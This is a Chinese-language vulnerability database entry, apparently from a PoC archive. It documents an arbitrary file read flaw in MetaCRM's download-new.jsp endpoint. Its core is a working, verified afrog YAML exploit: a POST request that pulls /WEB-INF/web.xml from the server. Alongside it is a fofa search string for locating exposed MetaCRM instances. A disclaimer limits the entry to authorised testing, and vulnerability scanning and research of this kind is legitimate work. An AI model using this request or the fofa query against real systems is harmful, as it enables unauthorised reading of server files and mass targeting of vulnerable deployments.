---
title: 'metacrm-download-new-fileread: MetaCRM美特crm系统download-new.jsp接口存在任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 美特
product: MetaCRM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/metacrm-download-new-fileread.yaml
biupoc_url: https://poc.biu.life/ti/PJXxu_rVSwcZnZIj_xbVLoUCpvZkCFMGQsjuR-_N-eb22xelk4pAfEwQqQlt81eli8vNXlv1VSdn5mBnsbqE1bjjfWkdaU43C2nZLNYimpIUfnEHkcX73kYkS0-TrC3FQjqDuDl4kNymCIJITBgTQHiL438EwHEtQpI
references:
- https://www.ihonker.com/thread-33380-1-1.html
- https://mrxn.net/jswz/metasoft-download-new-fileread.html
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
- https://mrxn.net/jswz/page/16
---

# metacrm-download-new-fileread: MetaCRM美特crm系统download-new.jsp接口存在任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PJXxu_rVSwcZnZIj_xbVLoUCpvZkCFMGQsjuR-_N-eb22xelk4pAfEwQqQlt81eli8vNXlv1VSdn5mBnsbqE1bjjfWkdaU43C2nZLNYimpIUfnEHkcX73kYkS0-TrC3FQjqDuDl4kNymCIJITBgTQHiL438EwHEtQpI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：MetaCRM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

MetaCRM美特crm系统download-new.jsp接口存在任意文件读取漏洞fofa: body="/common/scripts/basic.js" && body="www.metacrm.com.cn"

## PoC

```yaml
id: metacrm-download-new-fileread

info:
  name: MetaCRM美特crm系统download-new.jsp接口存在任意文件读取漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    MetaCRM美特crm系统download-new.jsp接口存在任意文件读取漏洞
    fofa: body="/common/scripts/basic.js" && body="www.metacrm.com.cn"
  reference:
    - https://mp.weixin.qq.com/s/3xxbwyqkcv5I52iJc7TJjQ
  tags: metaCRM,fileread
  created: 2025/09/09

rules:
  r0:
    request:
      method: POST
      path: /business/common/download-new.jsp
      body: |
        filename=1.png&page=/WEB-INF/web.xml
    expression: response.status == 200 && response.body.bcontains(b'<web-app') && response.body.bcontains(b'</web-app>')
expression: r0()
```

独立文件：[`pocs/2025/2025_metacrm-download-new-fileread-metacrm美特crm系统download-new-jsp接口存在任意文件读取漏洞.yaml`](../../pocs/2025/2025_metacrm-download-new-fileread-metacrm美特crm系统download-new-jsp接口存在任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/metacrm-download-new-fileread.yaml
- https://www.ihonker.com/thread-33380-1-1.html
- https://mrxn.net/jswz/metasoft-download-new-fileread.html
- https://mrxn.net/tag/%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96
- https://mrxn.net/jswz/page/16
